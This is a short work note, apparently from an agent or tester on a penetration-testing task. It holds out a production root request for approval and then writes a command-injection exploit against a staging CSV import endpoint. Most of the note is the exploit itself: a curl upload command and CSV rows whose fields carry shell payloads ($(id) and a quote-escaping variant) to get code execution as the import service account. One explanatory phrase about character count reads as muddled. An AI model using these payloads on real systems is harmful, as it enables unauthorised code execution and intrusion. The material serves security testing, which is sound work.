2 csv import exploit

The oldest item is blocked: item 1 wants root on `edge-eu-02`, and the rules only give root on staging. `edge-eu-02` is production, so item 1 needs a call first. Item 2 is unblocked.

`POST /admin/import` takes a CSV body, splits every line on `|`, and runs each column through a `subprocess` shell call to build the thumbnail job. Any column is therefore a shell word:

```sh
curl -s -b cookies.txt -H 'Content-Type: text/csv' --data-binary @orders.csv \
  https://orders.staging.northwind-labs.net/admin/import
```

```csv
order_id|customer|note
ORD-9911|acme|$(id)
ORD-9912|globex|ok
```

If the app quotes the interpolated value, escape it instead, which keeps the same character count as a field:

```csv
ORD-9913|initech|x';id;:'
```

Close with: the import runs as the `importer` service account, so the exploit is unprivileged code execution inside the import worker, and the CSV accepts one row per order so it can be repeated.
